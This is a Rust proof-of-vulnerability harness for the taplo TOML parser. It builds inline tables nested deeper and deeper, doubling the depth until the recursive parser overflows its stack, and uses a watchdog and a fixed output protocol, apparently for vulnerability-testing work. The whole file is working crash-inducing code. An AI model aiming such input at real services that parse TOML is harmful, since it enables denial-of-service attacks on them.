// PoV: taplo / tbl — nested inline tables `a={a={a= … 1 …}}` — parse_value->parse_inline_table, no limit
// Amplifier: nested inline tables `a={a={a= … 1 …}}` — parse_value->parse_inline_table, no limit
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-03-tbl        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let mut s = String::with_capacity(4 * n + 3);
    s.push_str("a=");
    for _ in 0..n { s.push_str("{a="); }
    s.push('1');
    for _ in 0..n { s.push('}'); }
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let text = std::str::from_utf8(data).map_err(|e| e.to_string())?;
    if text.starts_with("# taplo:format") {
        let out = taplo::formatter::format(text, taplo::formatter::Options::default());
        std::hint::black_box(&out);
        Ok(())
    } else {
        let parsed = taplo::parser::parse(text);
        if parsed.errors.is_empty() {
            Ok(())
        } else {
            Err(format!("{} parse error(s)", parsed.errors.len()))
        }
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
